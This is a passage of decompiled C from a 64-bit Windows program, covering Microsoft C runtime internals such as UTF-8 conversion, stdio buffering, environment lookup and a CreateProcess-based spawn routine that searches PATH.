  undefined1 auStack_78 [24];
  uint auStack_60 [6];
  ulonglong local_48;
  
  local_48 = DAT_14004b040 ^ (ulonglong)auStack_78;
  puVar5 = (uint *)&DAT_14004cba0;
  if (param_4 != (uint *)0x0) {
    puVar5 = param_4;
  }
  pbVar6 = (byte *)0x14001fe52;
  uVar2 = 1;
  if (param_2 != (byte *)0x0) {
    pbVar6 = param_2;
    uVar2 = param_3;
  }
  puVar10 = (uint *)(-(ulonglong)(param_2 != (byte *)0x0) & param_1);
  if (uVar2 == 0) {
LAB_140012212:
    uVar2 = 0xfffffffffffffffe;
  }
  else {
    if (*(short *)((longlong)puVar5 + 6) == 0) {
      uVar3 = FUN_140012178(pbVar6);
      uVar4 = (uint)uVar3;
      uVar8 = (ulonglong)(int)uVar4;
      bVar1 = *pbVar6;
      pbVar6 = pbVar6 + 1;
      if (uVar4 < 2) {
        if (puVar10 == (uint *)0x0) {
          return uVar8;
        }
        *puVar10 = (uint)bVar1;
        return uVar8;
      }
      if (uVar4 - 2 < 3) {
        bVar7 = (byte)uVar3;
        uVar4 = (1 << (7 - bVar7 & 0x1f)) - 1U & (uint)bVar1;
LAB_14001229d:
        uVar9 = (ulonglong)bVar7;
        uVar3 = uVar9;
        if (uVar2 <= uVar9) {
          uVar3 = uVar2;
        }
        while ((ulonglong)((longlong)pbVar6 - (longlong)param_2) < uVar3) {
          bVar1 = *pbVar6;
          pbVar6 = pbVar6 + 1;
          if ((bVar1 & 0xc0) != 0x80) goto LAB_140012346;
          uVar4 = bVar1 & 0x3f | uVar4 << 6;
        }
        if (uVar3 < uVar9) {
          *(ushort *)(puVar5 + 1) = (ushort)uVar8 & 0xff;
          *(ushort *)((longlong)puVar5 + 6) = (ushort)(byte)(bVar7 - (char)uVar3);
          *puVar5 = uVar4;
          goto LAB_140012212;
        }
        if ((0x7ff < uVar4 - 0xd800) && (uVar4 < 0x110000)) {
          auStack_60[2] = 0x80;
          auStack_60[3] = 0x800;
          auStack_60[4] = 0x10000;
          if (auStack_60[uVar8 & 0xff] <= uVar4) {
            if (puVar10 != (uint *)0x0) {
              *puVar10 = uVar4;
            }
            uVar2 = FUN_1400194f8(-(ulonglong)(uVar4 != 0) & uVar9,(undefined8 *)puVar5);
            return uVar2;
          }
        }
      }
    }
    else {
      bVar1 = (byte)puVar5[1];
      uVar8 = (ulonglong)bVar1;
      uVar4 = *puVar5;
      bVar7 = *(byte *)((longlong)puVar5 + 6);
      if ((((byte)(bVar1 - 2) < 3) && (bVar7 != 0)) && (bVar7 < bVar1)) goto LAB_14001229d;
    }
LAB_140012346:
    uVar2 = FUN_140019500((undefined8 *)puVar5,param_5);
  }
  return uVar2;
}


// Function: FUN_140012370

undefined8 FUN_140012370(byte *param_1,uint param_2,int *param_3,longlong param_4)

{
  ushort uVar1;
  undefined8 uVar2;
  int *piVar3;
  undefined8 local_res18 [2];
  
  piVar3 = &DAT_14004cba8;
  if (param_3 != (int *)0x0) {
    piVar3 = param_3;
  }
  uVar1 = (short)param_2 + 0x2400;
  if (*piVar3 == 0) {
    if (0x3ff < uVar1) {
      if ((ushort)((short)param_2 + 0x2800U) < 0x400) {
        *piVar3 = (param_2 & 0x27ff) * 0x400 + 0x10000;
        return 0;
      }
      uVar2 = FUN_140019454(param_1,param_2 & 0xffff,(undefined8 *)piVar3,param_4);
      return uVar2;
    }
  }
  else if (uVar1 < 0x400) {
    local_res18[0] = 0;
    uVar2 = FUN_140019454(param_1,(param_2 & 0x23ff) + *piVar3,local_res18,param_4);
    uVar2 = FUN_1400194f8(uVar2,(undefined8 *)piVar3);
    return uVar2;
  }
  uVar2 = FUN_140019500((undefined8 *)piVar3,param_4);
  return uVar2;
}


// Function: FUN_140012414

void FUN_140012414(undefined2 *param_1,byte *param_2,ulonglong param_3,uint *param_4,
                  longlong param_5)

{
  ulonglong uVar1;
  uint local_18 [4];
  
  local_18[0] = 0;
  uVar1 = FUN_1400121b0((ulonglong)local_18,param_2,param_3,param_4,param_5);
  if (uVar1 < 5) {
    if (0xffff < local_18[0]) {
      local_18[0] = 0xfffd;
    }
    if (param_1 != (undefined2 *)0x0) {
      *param_1 = (short)local_18[0];
    }
  }
  return;
}


// Function: FUN_14001245c

byte * FUN_14001245c(ushort *param_1,undefined8 *param_2,ulonglong param_3,uint *param_4,
                    longlong param_5)

{
  byte *pbVar1;
  ushort *puVar2;
  byte *pbVar3;
  byte *pbVar4;
  ulonglong uVar5;
  uint local_res8 [2];
  
  pbVar4 = (byte *)*param_2;
  pbVar3 = (byte *)0x0;
  puVar2 = param_1;
  if (param_1 == (ushort *)0x0) {
    while( true ) {
      if (*pbVar4 == 0) {
        uVar5 = 1;
      }
      else if (pbVar4[1] == 0) {
        uVar5 = 2;
      }
      else {
        uVar5 = (ulonglong)(pbVar4[2] != 0) + 3;
      }
      uVar5 = FUN_1400121b0(0,pbVar4,uVar5,param_4,param_5);
      if (uVar5 == 0xffffffffffffffff) {
        *(undefined1 *)(param_5 + 0x30) = 1;
        *(undefined4 *)(param_5 + 0x2c) = 0x2a;
        return (byte *)0xffffffffffffffff;
      }
      if (uVar5 == 0) break;
      pbVar4 = pbVar4 + uVar5;
      pbVar1 = pbVar3 + 1;
      if (uVar5 != 4) {
        pbVar1 = pbVar3;
      }
      pbVar3 = pbVar1 + 1;
    }
  }
  else {
    for (; param_3 != 0; param_3 = param_3 - 1) {
      if (*pbVar4 == 0) {
        uVar5 = 1;
      }
      else if (pbVar4[1] == 0) {
        uVar5 = 2;
      }
      else {
        uVar5 = (ulonglong)(pbVar4[2] != 0) + 3;
      }
      local_res8[0] = 0;
      uVar5 = FUN_1400121b0((ulonglong)local_res8,pbVar4,uVar5,param_4,param_5);
      if (uVar5 == 0xffffffffffffffff) {
        *param_2 = pbVar4;
        *(undefined1 *)(param_5 + 0x30) = 1;
        *(undefined4 *)(param_5 + 0x2c) = 0x2a;
        return (byte *)0xffffffffffffffff;
      }
      if (uVar5 == 0) {
        *puVar2 = 0;
        pbVar4 = pbVar3;
        break;
      }
      if (0xffff < local_res8[0]) {
        if (param_3 < 2) break;
        param_3 = param_3 - 1;
        *puVar2 = (ushort)(local_res8[0] - 0x10000 >> 10) | 0xd800;
        puVar2 = puVar2 + 1;
        local_res8[0] = (uint)((ushort)(local_res8[0] - 0x10000) & 0x3ff | 0xdc00);
      }
      *puVar2 = (ushort)local_res8[0];
      pbVar4 = pbVar4 + uVar5;
      puVar2 = puVar2 + 1;
    }
    *param_2 = pbVar4;
    pbVar3 = (byte *)((longlong)puVar2 - (longlong)param_1 >> 1);
  }
  return pbVar3;
}


// Function: FUN_140012614

bool FUN_140012614(void)

{
  return DAT_14004cbb0 == (DAT_14004b040 | 1);
}


// Function: FUN_14001262c

ulonglong FUN_14001262c(FILE *param_1)

{
  byte bVar1;
  uint uVar2;
  FILE *pFVar3;
  undefined7 extraout_var;
  ulonglong uVar4;
  
  pFVar3 = (FILE *)FUN_14000a7d0(2);
  if (param_1 == pFVar3) {
    uVar4 = CONCAT71((int7)((ulonglong)pFVar3 >> 8),1);
  }
  else {
    pFVar3 = (FILE *)FUN_14000a7d0(1);
    if (param_1 == pFVar3) {
      uVar2 = _fileno(param_1);
      bVar1 = FUN_140016c64(uVar2);
      uVar4 = CONCAT71(extraout_var,(int)CONCAT71(extraout_var,bVar1) != 0);
    }
    else {
      uVar4 = (ulonglong)pFVar3 & 0xffffffffffffff00;
    }
  }
  return uVar4;
}


// Function: FUN_140012678

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

ulonglong FUN_140012678(FILE *param_1)

{
  uint *puVar1;
  uint uVar2;
  FILE *pFVar3;
  LPVOID pvVar4;
  longlong *plVar5;
  
  pFVar3 = (FILE *)FUN_14001262c(param_1);
  if ((char)pFVar3 != '\0') {
    pFVar3 = (FILE *)FUN_14000a7d0(1);
    if (param_1 == pFVar3) {
      plVar5 = &DAT_14004cbb8;
    }
    else {
      pFVar3 = (FILE *)FUN_14000a7d0(2);
      if (param_1 != pFVar3) goto LAB_140012732;
      plVar5 = &DAT_14004cbc0;
    }
    _DAT_14004c288 = _DAT_14004c288 + 1;
    uVar2 = *(uint *)((longlong)&param_1->_base + 4);
    pFVar3 = (FILE *)(ulonglong)uVar2;
    if ((uVar2 & 0x4c0) == 0) {
      LOCK();
      puVar1 = (uint *)((longlong)&param_1->_base + 4);
      *puVar1 = *puVar1 | 0x282;
      UNLOCK();
      if (*plVar5 == 0) {
        pvVar4 = _malloc_base(0x1000);
        *plVar5 = (longlong)pvVar4;
        pFVar3 = (FILE *)FUN_14000f150((LPVOID)0x0);
      }
      if (*plVar5 == 0) {
        *(undefined4 *)&param_1->_base = 2;
        *(int **)&param_1->_cnt = &param_1->_file;
        param_1->_ptr = (char *)&param_1->_file;
        param_1->_charbuf = 2;
      }
      else {
        *(longlong *)&param_1->_cnt = *plVar5;
        pFVar3 = (FILE *)*plVar5;
        param_1->_ptr = (char *)pFVar3;
        *(undefined4 *)&param_1->_base = 0x1000;
        param_1->_charbuf = 0x1000;
      }
      return CONCAT71((int7)((ulonglong)pFVar3 >> 8),1);
    }
  }
LAB_140012732:
  return (ulonglong)pFVar3 & 0xffffffffffffff00;
}


// Function: FUN_140012740

void FUN_140012740(char param_1,FILE *param_2,longlong *param_3)

{
  uint *puVar1;
  
  if ((param_1 != '\0') && ((*(uint *)((longlong)&param_2->_base + 4) >> 9 & 1) != 0)) {
    FUN_14000aae0(param_2,param_3);
    LOCK();
    puVar1 = (uint *)((longlong)&param_2->_base + 4);
    *puVar1 = *puVar1 & 0xfffffd7f;
    UNLOCK();
    param_2->_charbuf = 0;
    *(undefined8 *)&param_2->_cnt = 0;
    param_2->_ptr = (char *)0x0;
  }
  return;
}


// Function: FUN_140012780

undefined8 FUN_140012780(undefined8 *param_1,ulonglong *param_2,byte *param_3)

{
  ulonglong uVar1;
  __acrt_ptd *p_Var2;
  longlong lVar3;
  longlong lVar4;
  char *pcVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  longlong lVar5;
  
  __acrt_lock(0xb);
  uVar8 = 0;
  if (param_1 != (undefined8 *)0x0) {
    *param_1 = 0;
    if (param_2 != (ulonglong *)0x0) {
      *param_2 = 0;
    }
    if (param_3 != (byte *)0x0) {
      lVar3 = FUN_140012874(param_3);
      if (lVar3 != 0) {
        lVar4 = -1;
        do {
          lVar5 = lVar4;
          lVar4 = lVar5 + 1;
        } while (*(char *)(lVar3 + lVar4) != '\0');
        uVar1 = lVar5 + 2;
        pcVar6 = _calloc_base(uVar1,1);
        *param_1 = pcVar6;
        if (pcVar6 == (char *)0x0) {
          p_Var2 = FUN_14000f0a0();
          uVar8 = 0xc;
          *(undefined4 *)p_Var2 = 0xc;
        }
        else {
          uVar7 = FUN_14000eab0(pcVar6,uVar1,lVar3);
          if ((int)uVar7 != 0) {
                    /* WARNING: Subroutine does not return */
            _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
          }
          if (param_2 != (ulonglong *)0x0) {
            *param_2 = uVar1;
          }
        }
      }
      goto LAB_140012835;
    }
  }
  p_Var2 = FUN_14000f0a0();
  uVar8 = 0x16;
  *(undefined4 *)p_Var2 = 0x16;
  FUN_14000eef8();
LAB_140012835:
  __acrt_unlock(0xb);
  return uVar8;
}


// Function: FUN_140012874

longlong FUN_140012874(byte *param_1)

{
  longlong *plVar1;
  byte *pbVar2;
  ulonglong uVar3;
  ulonglong uVar4;
  
  plVar1 = (longlong *)FUN_14000de98();
  if ((plVar1 != (longlong *)0x0) && (param_1 != (byte *)0x0)) {
    uVar4 = 0xffffffffffffffff;
    do {
      uVar4 = uVar4 + 1;
    } while (param_1[uVar4] != 0);
    pbVar2 = (byte *)*plVar1;
    while (pbVar2 != (byte *)0x0) {
      uVar3 = 0xffffffffffffffff;
      do {
        uVar3 = uVar3 + 1;
      } while (pbVar2[uVar3] != 0);
      if (((uVar4 < uVar3) && (pbVar2[uVar4] == 0x3d)) &&
         (uVar3 = FUN_140019520(pbVar2,param_1,uVar4), (int)uVar3 == 0)) {
        return *plVar1 + 1 + uVar4;
      }
      plVar1 = plVar1 + 1;
      pbVar2 = (byte *)*plVar1;
    }
  }
  return 0;
}


// Function: FUN_140012900

void FUN_140012900(undefined8 *param_1,ulonglong *param_2,byte *param_3)

{
  FUN_140012780(param_1,param_2,param_3);
  return;
}


// Function: operator()<>

/* Library Function - Multiple Matches With Same Base Name
    public: bool __cdecl __crt_seh_guarded_call<bool>::operator()<class
   <lambda_24016bbcb8f60cbe41e899a2382ed12a>,class <lambda_f9f2d660215b636168e2032e31cf969c> &
   __ptr64,class <lambda_7fbd5cec917a4378cbcd803f78c7a734> >(class
   <lambda_24016bbcb8f60cbe41e899a2382ed12a> && __ptr64,class
   <lambda_f9f2d660215b636168e2032e31cf969c> & __ptr64,class
   <lambda_7fbd5cec917a4378cbcd803f78c7a734> && __ptr64) __ptr64
    public: bool __cdecl __crt_seh_guarded_call<bool>::operator()<class
   <lambda_a22f0c497e5168315e06dae667770027>,class <lambda_a094494068278ba5130ab06e1292f60a> &
   __ptr64,class <lambda_24dc10c13f43218c635520766e23e324> >(class
   <lambda_a22f0c497e5168315e06dae667770027> && __ptr64,class
   <lambda_a094494068278ba5130ab06e1292f60a> & __ptr64,class
   <lambda_24dc10c13f43218c635520766e23e324> && __ptr64) __ptr64
    public: bool __cdecl __crt_seh_guarded_call<bool>::operator()<class
   <lambda_fb01e4b6cb0b58be62120d2a518119ce>,class <lambda_45edfab556fcff821d8a41c06e3d46c0> &
   __ptr64,class <lambda_8a9bf702b7f902ca2f9107a173e0fbe3> >(class
   <lambda_fb01e4b6cb0b58be62120d2a518119ce> && __ptr64,class
   <lambda_45edfab556fcff821d8a41c06e3d46c0> & __ptr64,class
   <lambda_8a9bf702b7f902ca2f9107a173e0fbe3> && __ptr64) __ptr64
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

ulonglong operator()<>(undefined8 param_1,int *param_2,undefined8 *param_3,int *param_4)

{
  ulonglong uVar1;
  undefined8 uVar2;
  
  __acrt_lock(*param_2);
  uVar1 = FUN_140012e20(param_3);
  uVar2 = __acrt_unlock(*param_4);
  return CONCAT71((int7)((ulonglong)uVar2 >> 8),(char)uVar1);
}


// Function: FUN_140012960

HANDLE FUN_140012960(uint param_1,undefined1 (*param_2) [16],longlong *param_3,longlong *param_4)

{
  undefined4 uVar1;
  int iVar2;
  __acrt_ptd *p_Var3;
  undefined1 (*pauVar4) [16];
  undefined1 (*pauVar5) [16];
  undefined1 (*pauVar6) [16];
  undefined8 uVar7;
  char *pcVar8;
  longlong lVar9;
  ulonglong uVar11;
  undefined *puVar12;
  HANDLE pvVar13;
  longlong lVar10;
  
  if ((((param_2 == (undefined1 (*) [16])0x0) || ((*param_2)[0] == '\0')) ||
      (param_3 == (longlong *)0x0)) ||
     (((char *)*param_3 == (char *)0x0 || (*(char *)*param_3 == '\0')))) {
    p_Var3 = FUN_14000f0a0();
    *(undefined4 *)p_Var3 = 0x16;
    FUN_14000eef8();
    return (HANDLE)0xffffffffffffffff;
  }
  pauVar4 = FUN_14001d3c0(param_2,0x5c);
  pauVar5 = FUN_14001d3c0(param_2,0x2f);
  pvVar13 = (HANDLE)0xffffffffffffffff;
  pauVar6 = param_2;
  if (pauVar5 == (undefined1 (*) [16])0x0) {
    if ((pauVar4 == (undefined1 (*) [16])0x0) &&
       (pauVar4 = FUN_14001d3c0(param_2,0x3a), pauVar4 == (undefined1 (*) [16])0x0)) {
      lVar9 = -1;
      do {
        lVar10 = lVar9;
        lVar9 = lVar10 + 1;
      } while ((*param_2)[lVar9] != '\0');
      uVar11 = lVar10 + 4;
      pauVar6 = _calloc_base(uVar11,1);
      if (pauVar6 == (undefined1 (*) [16])0x0) {
        pauVar5 = (undefined1 (*) [16])0x0;
        goto LAB_140012a4a;
      }
      uVar7 = FUN_14000eab0((char *)pauVar6,uVar11,0x140021904);
      if (((int)uVar7 != 0) ||
         (uVar7 = FUN_1400196d0((char *)pauVar6,uVar11,(longlong)param_2), (int)uVar7 != 0))
      goto LAB_140012b99;
      FUN_14000f150((LPVOID)0x0);
      pauVar4 = (undefined1 (*) [16])(*pauVar6 + 2);
    }
  }
  else if ((pauVar4 == (undefined1 (*) [16])0x0) || (pauVar4 < pauVar5)) {
    pauVar4 = pauVar5;
  }
  pauVar5 = pauVar6;
  if (param_2 == pauVar6) {
    pauVar5 = (undefined1 (*) [16])0x0;
  }
  pauVar4 = FUN_14001d3c0(pauVar4,0x2e);
  if (pauVar4 == (undefined1 (*) [16])0x0) {
    lVar9 = -1;
    do {
      lVar10 = lVar9;
      lVar9 = lVar10 + 1;
    } while ((*pauVar6)[lVar9] != '\0');
    pcVar8 = _calloc_base(lVar10 + 6,1);
    if (pcVar8 == (char *)0x0) {
      pcVar8 = (char *)0x0;
    }
    else {
      uVar7 = FUN_14000eab0(pcVar8,lVar10 + 6,(longlong)pauVar6);
      if ((int)uVar7 != 0) {
LAB_140012b99:
                    /* WARNING: Subroutine does not return */
        _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
      }
      p_Var3 = FUN_14000f0a0();
      puVar12 = &DAT_140021908;
      uVar1 = *(undefined4 *)p_Var3;
      do {
        uVar7 = FUN_14000eab0(pcVar8 + lVar9,5,(longlong)puVar12);
        if ((int)uVar7 != 0) goto LAB_140012b99;
        iVar2 = FUN_1400136e4(pcVar8,0);
        if (iVar2 == 0) {
          p_Var3 = FUN_14000f0a0();
          *(undefined4 *)p_Var3 = uVar1;
          pvVar13 = FUN_140012bb0(param_1,pcVar8,param_3,param_4);
          break;
        }
        puVar12 = puVar12 + 5;
      } while (puVar12 != &DAT_14002191c);
    }
    FUN_14000f150(pcVar8);
  }
  else {
    iVar2 = FUN_1400136e4((char *)pauVar6,0);
    if (iVar2 == 0) {
      pvVar13 = FUN_140012bb0(param_1,(char *)pauVar6,param_3,param_4);
    }
  }
LAB_140012a4a:
  FUN_14000f150(pauVar5);
  return pvVar13;
}


// Function: FUN_140012bb0

HANDLE FUN_140012bb0(uint param_1,char *param_2,longlong *param_3,longlong *param_4)

{
  HANDLE hObject;
  HANDLE hObject_00;
  bool bVar1;
  int iVar2;
  BOOL BVar3;
  DWORD DVar4;
  __acrt_ptd *p_Var5;
  LPCWSTR pWVar6;
  HANDLE pvVar7;
  DWORD local_res10 [2];
  LPVOID local_c8;
  uchar *local_c0;
  char *local_b8;
  __uint64 local_b0;
  _PROCESS_INFORMATION local_a8;
  _STARTUPINFOW local_88;
  
  if ((param_2 == (char *)0x0) || (param_3 == (longlong *)0x0)) {
LAB_140012be3:
    p_Var5 = FUN_14000f0a0();
    *(undefined4 *)p_Var5 = 0x16;
    FUN_14000eef8();
    return (HANDLE)0xffffffffffffffff;
  }
  if (4 < param_1) {
    p_Var5 = FUN_14000f07c();
    *(undefined4 *)p_Var5 = 0;
    goto LAB_140012be3;
  }
  local_b8 = (char *)0x0;
  local_c8 = (LPVOID)0x0;
  iVar2 = FUN_140019a4c(param_3,param_4,&local_b8,&local_c8);
  pvVar7 = (HANDLE)0xffffffffffffffff;
  if (iVar2 == -1) goto LAB_140012c34;
  local_c0 = (uchar *)0x0;
  local_b0 = 0;
  bVar1 = accumulate_inheritable_handles(&local_c0,&local_b0,param_1 != 4);
  if (bVar1) {
    p_Var5 = FUN_14000f07c();
    *(undefined4 *)p_Var5 = 0;
    FUN_14001d600((undefined1 (*) [32])&local_88,0,0x68);
    local_88.cbReserved2 = (WORD)local_b0;
    local_88.lpReserved2 = local_c0;
    local_a8.dwProcessId = 0;
    local_a8.dwThreadId = 0;
    local_88.cb = 0x68;
    DVar4 = 8;
    if (param_1 != 4) {
      DVar4 = 0;
    }
    local_a8.hProcess = (HANDLE)0x0;
    local_a8.hThread = (HANDLE)0x0;
    pWVar6 = FUN_140019bb0(param_2,local_b8,(LPSECURITY_ATTRIBUTES)0x0,(LPSECURITY_ATTRIBUTES)0x0,1,
                           DVar4,local_c8,(char *)0x0,&local_88,&local_a8);
    hObject_00 = local_a8.hThread;
    hObject = local_a8.hProcess;
    if ((int)pWVar6 == 0) {
LAB_140012d6b:
      DVar4 = GetLastError();
      FUN_14000f030(DVar4);
      if (hObject_00 != (HANDLE)0xffffffffffffffff) {
        CloseHandle(hObject_00);
      }
      if (hObject != (HANDLE)0xffffffffffffffff) {
        CloseHandle(hObject);
      }
    }
    else {
      if (param_1 == 2) {
                    /* WARNING: Subroutine does not return */
        FUN_14000e27c(0);
      }
      if (param_1 == 0) {
        WaitForSingleObject(local_a8.hProcess,0xffffffff);
        local_res10[0] = 0;
        BVar3 = GetExitCodeProcess(local_a8.hProcess,local_res10);
        if (BVar3 == 0) goto LAB_140012d6b;
        pvVar7 = (HANDLE)(longlong)(int)local_res10[0];
        if (hObject_00 != (HANDLE)0xffffffffffffffff) {
          CloseHandle(hObject_00);
        }
        if (hObject != (HANDLE)0xffffffffffffffff) {
          CloseHandle(hObject);
        }
      }
      else {
        if (param_1 != 4) {
          if (local_a8.hThread != (HANDLE)0xffffffffffffffff) {
            CloseHandle(local_a8.hThread);
          }
          FUN_14000f150(local_c0);
          local_c0 = (uchar *)0x0;
          FUN_14000f150(local_c8);
          local_c8 = (LPVOID)0x0;
          FUN_14000f150(local_b8);
          return hObject;
        }
        if (local_a8.hThread != (HANDLE)0xffffffffffffffff) {
          CloseHandle(local_a8.hThread);
        }
        pvVar7 = (HANDLE)0x0;
        if (hObject != (HANDLE)0xffffffffffffffff) {
          CloseHandle(hObject);
        }
      }
    }
  }
  FUN_14000f150(local_c0);
  local_c0 = (uchar *)0x0;
LAB_140012c34:
  FUN_14000f150(local_c8);
  local_c8 = (LPVOID)0x0;
  FUN_14000f150(local_b8);
  return pvVar7;
}


// Function: FUN_140012e20

ulonglong FUN_140012e20(undefined8 *param_1)

{
  byte bVar1;
  __acrt_ptd *p_Var2;
  undefined4 *puVar3;
  ulonglong uVar4;
  undefined8 uVar5;
  ushort uVar6;
  ulonglong uVar7;
  ulonglong uVar8;
  longlong lVar9;
  ulonglong uVar10;
  undefined1 (*pauVar11) [32];
  undefined1 (*pauVar12) [32];
  undefined1 (*pauVar13) [32];
  
  uVar7 = 0;
  **(undefined8 **)*param_1 = 0;
  **(undefined8 **)param_1[1] = 0;
  uVar8 = (ulonglong)DAT_14004c920;
  uVar10 = uVar8;
  while ((uVar8 != 0 &&
         (uVar10 = uVar10 - 1,
         *(char *)((&DAT_14004c520)[uVar10 >> 6] + 0x38 + (ulonglong)((uint)uVar10 & 0x3f) * 0x48)
         != '\0'))) {
    uVar8 = uVar8 - 1;
  }
  if (0x1c70 < uVar8) {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 0xc;
    return (ulonglong)p_Var2 & 0xffffffffffffff00;
  }
  uVar6 = (short)uVar8 * 9 + 4;
  puVar3 = _calloc_base((ulonglong)uVar6,1);
  if (puVar3 == (undefined4 *)0x0) {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 0xc;
    goto LAB_140012ff2;
  }
  *puVar3 = (int)uVar8;
  pauVar12 = (undefined1 (*) [32])(puVar3 + 1);
  pauVar13 = (undefined1 (*) [32])(*pauVar12 + uVar8);
  uVar10 = uVar7;
  pauVar11 = pauVar13;
  if (uVar8 != 0) {
    do {
      uVar4 = (ulonglong)((uint)uVar10 & 0x3f);
      lVar9 = (&DAT_14004c520)[uVar10 >> 6];
      bVar1 = *(byte *)(lVar9 + 0x38 + uVar4 * 0x48);
      if ((bVar1 & 0x10) == 0) {
        (*pauVar12)[uVar10] = bVar1;
        uVar5 = *(undefined8 *)(lVar9 + 0x28 + uVar4 * 0x48);
      }
      else {
        (*pauVar12)[uVar10] = 0;
        uVar5 = 0xffffffffffffffff;
      }
      *(undefined8 *)*pauVar11 = uVar5;
      uVar10 = uVar10 + 1;
      pauVar11 = (undefined1 (*) [32])(*pauVar11 + 8);
    } while (uVar10 != uVar8);
  }
  if (*(char *)param_1[2] == '\0') {
    uVar10 = 3;
    if (uVar8 < 3) {
      uVar10 = uVar8;
    }
    if (uVar10 != 0) {
      if ((1 < uVar10) &&
         (((undefined1 (*) [32])(pauVar13[-1] + uVar10 * 8 + 0x18) < pauVar12 ||
          ((undefined1 (*) [32])((longlong)puVar3 + uVar10 + 3) < pauVar13)))) {
        uVar8 = uVar10 & 0xfffffffffffffffe;
        do {
          uVar7 = uVar7 + 2;
        } while (uVar7 != uVar8);
        FUN_14001d600(pauVar12,0,uVar8);
        pauVar12 = (undefined1 (*) [32])(*pauVar12 + uVar8);
        FUN_14001d600(pauVar13,0xff,uVar8 * 8);
        pauVar13 = (undefined1 (*) [32])(*pauVar13 + uVar8 * 8);
        if (uVar7 == uVar10) goto LAB_140012fd6;
      }
      lVar9 = uVar10 - uVar7;
      do {
        (*pauVar12)[0] = 0;
        pauVar12 = (undefined1 (*) [32])(*pauVar12 + 1);
        *(undefined8 *)*pauVar13 = 0xffffffffffffffff;
        pauVar13 = (undefined1 (*) [32])(*pauVar13 + 8);
        lVar9 = lVar9 + -1;
      } while (lVar9 != 0);
    }
  }
LAB_140012fd6:
  uVar7 = 1;
  **(undefined8 **)*param_1 = puVar3;
  **(ulonglong **)param_1[1] = (ulonglong)uVar6;
LAB_140012ff2:
  uVar5 = FUN_14000f150((LPVOID)0x0);
  return CONCAT71((int7)((ulonglong)uVar5 >> 8),(char)uVar7);
}


// Function: accumulate_inheritable_handles

/* Library Function - Single Match
    bool __cdecl accumulate_inheritable_handles(unsigned char * __ptr64 * __ptr64 const,unsigned
   __int64 * __ptr64 const,bool)
   
   Libraries: Visual Studio 2015, Visual Studio 2017, Visual Studio 2019 */

bool __cdecl accumulate_inheritable_handles(uchar **param_1,__uint64 *param_2,bool param_3)

{
  ulonglong uVar1;
  uchar **local_res8;
  __uint64 *local_res10;
  undefined1 local_res18 [8];
  undefined1 local_res20 [8];
  int local_28 [2];
  uchar ***local_20;
  __uint64 **local_18;
  undefined1 *local_10;
  
  local_20 = &local_res8;
  local_18 = &local_res10;
  local_10 = local_res18;
  local_28[0] = 7;
  local_28[1] = 7;
  local_res8 = param_1;
  local_res10 = param_2;
  local_res18[0] = param_3;
  uVar1 = operator()<>(local_res20,local_28 + 1,&local_20,local_28);
  return SUB81(uVar1,0);
}


// Function: FUN_14001307c

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

HANDLE FUN_14001307c(uint param_1,undefined1 (*param_2) [16],longlong *param_3,longlong *param_4)

{
  int iVar1;
  bool bVar2;
  bool bVar3;
  int iVar4;
  __acrt_ptd *p_Var5;
  HANDLE pvVar6;
  __acrt_ptd *p_Var7;
  char *pcVar8;
  undefined1 (*pauVar9) [16];
  undefined1 (*pauVar10) [16];
  undefined8 uVar11;
  longlong lVar12;
  longlong lVar13;
  undefined1 auStackY_b8 [32];
  char *local_88;
  undefined2 local_80 [2];
  uint local_7c;
  longlong *local_78;
  char *local_70;
  longlong *local_68;
  byte local_60 [8];
  ulonglong local_58;
  
  local_58 = DAT_14004b040 ^ (ulonglong)auStackY_b8;
  local_7c = param_1;
  local_78 = param_3;
  local_68 = param_4;
  if ((((param_2 == (undefined1 (*) [16])0x0) || ((*param_2)[0] == '\0')) ||
      (param_3 == (longlong *)0x0)) ||
     (((char *)*param_3 == (char *)0x0 || (*(char *)*param_3 == '\0')))) {
    p_Var5 = FUN_14000f0a0();
    *(undefined4 *)p_Var5 = 0x16;
    FUN_14000eef8();
    pvVar6 = (HANDLE)0xffffffffffffffff;
  }
  else {
    p_Var5 = FUN_14000f0a0();
    iVar1 = *(int *)p_Var5;
    *(undefined4 *)p_Var5 = 0;
    pvVar6 = thunk_FUN_140012960(param_1,param_2,param_3,param_4);
    if (pvVar6 == (HANDLE)0xffffffffffffffff) {
      p_Var7 = FUN_14000f0a0();
      if (*(int *)p_Var7 == 2) {
        pcVar8 = FUN_140006bcc((ulonglong)param_2,'\\');
        if (((pcVar8 == (char *)0x0) &&
            (pcVar8 = FUN_140006bcc((ulonglong)param_2,'/'), pcVar8 == (char *)0x0)) &&
           ((*param_2)[1] != ':')) {
          local_60[0] = 0x50;
          local_60[1] = 0x41;
          local_60[2] = 0x54;
          local_60[3] = 0x48;
          local_60[4] = 0;
          local_88 = (char *)0x0;
          iVar4 = FUN_140012900(&local_88,(ulonglong *)0x0,local_60);
          if (iVar4 == 0) {
            if (local_88 == (char *)0x0) {
              pcVar8 = (char *)0x0;
            }
            else {
              pauVar9 = _calloc_base(0x104,1);
              pcVar8 = local_88;
              if (pauVar9 == (undefined1 (*) [16])0x0) {
                pauVar9 = (undefined1 (*) [16])0x0;
              }
              else {
                do {
                  do {
                    local_70 = FUN_140019e68(pcVar8,(char *)pauVar9,0x103);
                    if ((local_70 == (char *)0x0) || ((*pauVar9)[0] == '\0')) goto LAB_14001334f;
                    lVar12 = -1;
                    do {
                      lVar13 = lVar12;
                      lVar12 = lVar13 + 1;
                    } while ((*pauVar9)[lVar12] != '\0');
                    pauVar10 = FUN_14001d3c0(pauVar9,0x5c);
                    if (((undefined1 (*) [16])(*pauVar9 + lVar13) != pauVar10) &&
                       (pauVar10 = FUN_14001d3c0(pauVar9,0x2f),
                       (undefined1 (*) [16])(*pauVar9 + lVar13) != pauVar10)) {
                      local_80[0] = 0x5c;
                      uVar11 = FUN_1400196d0((char *)pauVar9,0x104,(longlong)local_80);
                      if ((int)uVar11 != 0) {
                    /* WARNING: Subroutine does not return */
                        _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
                      }
                    }
                    lVar12 = -1;
                    do {
